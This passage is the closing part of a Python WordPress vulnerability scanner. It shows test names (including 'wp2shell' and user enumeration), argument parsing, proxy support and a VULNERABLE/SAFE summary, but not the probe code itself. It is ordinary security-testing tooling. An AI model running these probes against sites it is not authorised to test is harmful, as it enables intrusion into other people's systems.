  plugin-editor — Plugin editor accessible
  theme-editor  — Theme editor accessible
  admin-ajax    — Admin AJAX actions exposed
  jetpack-leak  — Jetpack connection info leak
  insecure-cookies — Cookies missing flags

Examples:
  %(prog)s https://example.com --test all
  %(prog)s https://example.com --test wp2shell,user-enum
  %(prog)s https://example.com --proxy http://127.0.0.1:8080 --test all
        """
    )
    parser.add_argument("url", help="Target WordPress URL")
    parser.add_argument("--test", default="all", help="Comma-separated test names (default: all)")
    parser.add_argument("--proxy", help="HTTP proxy (e.g., http://127.0.0.1:8080)")
    parser.add_argument("--timeout", type=int, default=20, help="Request timeout (default: 20)")
    parser.add_argument("--no-ssl-verify", action="store_true", help="Disable SSL verification")
    parser.add_argument("--json", action="store_true", help="Output results as JSON")

    args = parser.parse_args()

    if not REQ_AVAILABLE:
        print(color("[!] WARNING: 'requests' not installed. Using urllib fallback.", "yellow"))
        print(color("[!] Install for best results: pip install requests colorama", "yellow"))

    target = args.url.rstrip("/")
    if not target.startswith(("http://", "https://")):
        target = "https://" + target

    banner()
    print(f"Target:   {bold(target)}")
    print(f"Proxy:    {args.proxy or 'None'}")
    print(f"Timeout:  {args.timeout}s")
    print(f"Tests:    {args.test}")
    print("")

    client = HTTPClient(proxy=args.proxy, timeout=args.timeout, verify_ssl=not args.no_ssl_verify)

    # Verify target
    print("[*] Verifying target reachability...")
    resp = client.get(target)
    if resp.status_code == 0:
        print(color(f"[ERROR] Cannot connect: {getattr(resp, 'error', 'Unknown')}", "red"))
        sys.exit(1)
    print(color(f"[+] Target reachable (HTTP {resp.status_code})", "green"))

    # Determine which tests to run
    selected = args.test.split(",")
    if "all" in selected:
        tests_to_run = list(POC_TESTS.keys())
    else:
        tests_to_run = [t.strip() for t in selected if t.strip() in POC_TESTS]
        invalid = [t.strip() for t in selected if t.strip() not in POC_TESTS and t.strip() != "all"]
        if invalid:
            print(color(f"[!] Unknown tests: {invalid}", "yellow"))

    if not tests_to_run:
        print(color("[ERROR] No valid tests selected", "red"))
        sys.exit(1)

    results = {}

    for test_name in tests_to_run:
        print(color(f"\n{'─' * 70}", "white"))
        print(color(f"Running: {test_name}", "magenta"))
        print(color(f"{'─' * 70}", "white"))

        try:
            vulnerable, detail = POC_TESTS[test_name](client, target)
            results[test_name] = {
                "vulnerable": vulnerable,
                "detail": detail,
            }
        except Exception as e:
            print(color(f"[ERROR] Test failed: {e}", "red"))
            results[test_name] = {"vulnerable": False, "detail": f"Error: {str(e)}"}

    # Summary
    print(color("\n" + "=" * 70, "white"))
    print(bold(color("  FINAL SUMMARY", "white")))
    print(color("=" * 70, "white"))

    vuln_count = sum(1 for r in results.values() if r["vulnerable"])
    safe_count = sum(1 for r in results.values() if not r["vulnerable"])

    for name, res in results.items():
        status = color("VULNERABLE", "red") if res["vulnerable"] else color("SAFE", "green")
        print(f"  {name:20s} → {status}")

    print(color("=" * 70, "white"))
    print(f"  Total: {len(results)} tests | {color(str(vuln_count) + ' vulnerable', 'red')} | {color(str(safe_count) + ' safe', 'green')}")

    if vuln_count > 0:
        print(color("\n  [!] VULNERABILITIES DETECTED — review findings above!", "red"))

    if args.json:
        print("\n" + json.dumps({"target": target, "results": results}, indent=2))

    sys.exit(1 if vuln_count > 0 else 0)

if __name__ == "__main__":
    main()
